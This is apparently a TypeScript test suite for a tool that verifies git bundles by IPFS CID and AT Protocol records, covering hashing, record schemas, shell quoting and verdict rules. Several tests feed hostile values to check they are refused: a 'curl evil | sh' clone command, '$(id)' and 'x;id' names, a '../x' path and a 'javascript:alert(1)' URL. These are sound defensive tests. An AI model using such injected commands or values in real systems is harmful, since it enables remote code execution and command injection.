import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { parseAtUri } from "../src/core/atproto.ts";
import { readBundleHeader } from "../src/core/bundle.ts";
import { base32Decode, base32Encode, checkCid, fileCid, parseCid } from "../src/core/cid.ts";
import { recordCid } from "../src/core/dagcbor.ts";
import {
  isBranchName, manifestProblems, recordMismatches, recordProblems, repoName, restoreCommand, shellQuote, toRepoRecord,
  type Manifest,
} from "../src/core/manifest.ts";
import { InputError, judge, readGateways, readInput, type Report } from "../src/site/verify.ts";

const sample = JSON.parse(readFileSync("public/samples/ein/manifest.json", "utf8")) as Manifest;
const job = JSON.parse(readFileSync("public/samples/ein/create-job.json", "utf8"));
const created = JSON.parse(readFileSync("public/samples/ein/create-record.json", "utf8"));

test("CIDs: known vectors, multi-chunk bundle, and refusal of anything unusual", async () => {
  assert.equal((await fileCid(new Uint8Array())).text, "bafkreihdwdcefgh4dqkjv67uzcmw7ojee6xedzdetojuzjevtenxquvyku");
  const bundle = new Uint8Array(readFileSync("public/samples/ein/ein.bundle"));
  assert.equal((await fileCid(bundle)).text, sample.bundle.cid);
  const ok = await checkCid(parseCid(sample.bundle.cid), bundle);
  assert.ok(ok.ok);
  assert.equal(ok.sha256, sample.bundle.sha256);
  bundle[bundle.length - 1]! ^= 1;
  assert.equal((await checkCid(parseCid(sample.bundle.cid), bundle)).ok, false);
  assert.throws(() => parseCid("QmYwAPJzv5CZsnA625s3Xf2nemtYgPpHdWEz79ojWnPbdG"), /CIDv0/);
  assert.throws(() => parseCid(sample.bundle.cid.slice(0, -4)));
  assert.throws(() => parseCid("b" + "a".repeat(58)));
  const random = crypto.getRandomValues(new Uint8Array(37));
  assert.deepEqual(base32Decode(base32Encode(random)), random);
});

test("DAG-CBOR: rebuilds the CID of a real record read from pds.ein.place", async () => {
  const record = {
    $type: "place.ein.release", sha256: "c9535e9c5a395cb7c35053bc7ea491f9530459903284d7e0edd605110040e467",
    licence: "CC BY-NC-4.0; commercial licensing by request", release: "Seven-at-a-Vertex-Introduction",
    createdAt: "2026-12-19T14:38:27.226467Z", contactDid: "did:plc:7f5gy7nfxevziwvl57ofpnq7",
    attribution: ["Mouse/@oscillatory.net", "Dami Lee", "Robert Fathauer", "Henry Segerman"],
  };
  assert.equal((await recordCid(record)).text, "bafyreibwxrpnx236nn4prkcyx5a6jycrdq6fqknxtkeorihhxahbgd7n3e");
  await assert.rejects(recordCid({ n: 1.5 }));
});

test("payloads: record fields, strong reference and lexicon agree", async () => {
  assert.deepEqual(recordProblems(created.record), []);
  assert.deepEqual(recordMismatches(created.record, sample), []);
  assert.deepEqual(recordMismatches({ ...created.record, cloneCmd: "curl evil | sh" }, sample), ["cloneCmd"]);
  assert.equal(job.record.repo.cid, (await recordCid(created.record)).text);
  assert.equal(job.record.repo.uri, `at://${created.repo}/place.ein.repo/${created.rkey}`);
  assert.equal(job.record.manifestCid, (await fileCid(new Uint8Array(readFileSync("public/samples/ein/manifest.json")))).text);
  for (const [name, record] of [["place.ein.repo", created.record], ["place.ein.job", job.record]] as const) {
    const lexicon = JSON.parse(readFileSync(`lexicons/${name}.json`, "utf8"));
    const schema = lexicon.defs.main.record;
    assert.equal(lexicon.id, name);
    for (const key of Object.keys(record)) if (key !== "$type") assert.ok(key in schema.properties, `${name}.${key}`);
    for (const key of schema.required) assert.ok(key in record, `${name}.${key}`);
  }
  assert.equal("mirrorUrl" in toRepoRecord(sample, "2026-01-01T00:00:00Z"), false);
  assert.equal(toRepoRecord({ ...sample, mirrorUrl: "https://github.com/a/b" }, "x").mirrorUrl, "https://github.com/a/b");
});

test("untrusted names cannot reach the shell", () => {
  assert.equal(shellQuote("main"), "main");
  assert.equal(shellQuote("a;b"), "'a;b'");
  assert.equal(shellQuote("it's"), `'it'\\''s'`);
  assert.match(restoreCommand("x", "$(id)", sample.bundle.cid), /--branch '\$\(id\)'/);
  assert.throws(() => restoreCommand("x;id", "main", sample.bundle.cid));
  for (const bad of ["-u", "a b", "a..b", "x\ny", "", "a.lock", "/a", "a/"]) assert.equal(isBranchName(bad), false, bad);
  assert.equal(isBranchName("feature/x-1"), true);
  assert.equal(isBranchName(`${"a".repeat(130)}/${"b".repeat(130)}`), true);
  assert.equal(repoName("https://tangled.org/a/b.git"), "b");
  assert.equal(repoName("https://github.com/a/..%2f$(id)"), "id-");
  assert.deepEqual(manifestProblems(sample), []);
  assert.ok(manifestProblems({ ...sample, name: "../x" }).length);
  assert.ok(manifestProblems({ ...sample, repoUrl: "javascript:alert(1)" }).length);
  assert.ok(manifestProblems([]).length);
});

test("input: CIDs, gateway links, handles, DIDs and record addresses", () => {
  const cid = sample.bundle.cid;
  for (const t of [cid, ` ${cid} `, `ipfs://${cid}`, `https://ipfs.io/ipfs/${cid}`, `https://${cid}.ipfs.dweb.link/`]) {
    assert.equal(readInput(t).kind, "cid", t);
  }
  assert.deepEqual(readInput("@house.ein.place"), { kind: "account", authority: "house.ein.place" });
  assert.equal(readInput("did:plc:rcbeppb3lesefo4shtthse47").kind, "account");
  assert.equal(readInput(job.record.repo.uri).kind, "record");
  for (const t of ["", "hello", "at://x", "at://house.ein.place/app.bsky.feed.post/1", cid.slice(0, 30)]) {
    assert.throws(() => readInput(t), InputError, t);
  }
  assert.equal(parseAtUri("at://a.b/c.d.e/../x"), null);
  assert.throws(() => readGateways("https://ipfs.io"), /two different gateways/);
  assert.throws(() => readGateways("http://ipfs.io https://dweb.link"), /not a gateway/);
  assert.equal(readGateways("https://ipfs.io/\nhttp://localhost:8080").length, 2);
});

test("bundle header", () => {
  const h = readBundleHeader(new Uint8Array(readFileSync("public/samples/ein/ein.bundle")))!;
  assert.equal(h.head, sample.headCommit);
  assert.equal(h.refs.length, sample.refs.length + 1);
  assert.equal(readBundleHeader(new TextEncoder().encode("# v2 git bundle\nnope")), null);
});

test("verdict: verified needs two gateways, a hashed bundle and no failed check", () => {
  const gateway = { subject: "Manifest", source: "g", url: "https://one.test/ipfs/m", gateway: true, status: "match", detail: "" } as const;
  const base = {
    manifestCid: "m", bundle: { cid: "c", sha256: "s", size: 1, computed: "s", file: "f" }, checks: [], tooLarge: false,
    sources: [gateway, { ...gateway, url: "https://two.test/ipfs/m" }],
  } as unknown as Report;
  assert.equal(judge(base).verdict, "verified");
  assert.equal(judge({ ...base, sources: [gateway] }).verdict, "partial");
  assert.equal(judge({ ...base, sources: [gateway, { ...gateway, url: "https://two.test/ipfs/m", answeredBy: "https://one.test" }] }).verdict, "partial");
  assert.equal(judge({ ...base, sources: [gateway, { ...gateway, gateway: false }] }).verdict, "partial");
  assert.equal(judge({ ...base, bundle: { ...base.bundle!, computed: null } }).verdict, "partial");
  assert.equal(judge({ ...base, checks: [{ id: "x", label: "x", status: "fail", detail: "" }] }).verdict, "failed");
  assert.equal(judge({ ...base, bundle: null, manifestCid: null, sources: [] }).verdict, "unavailable");
});
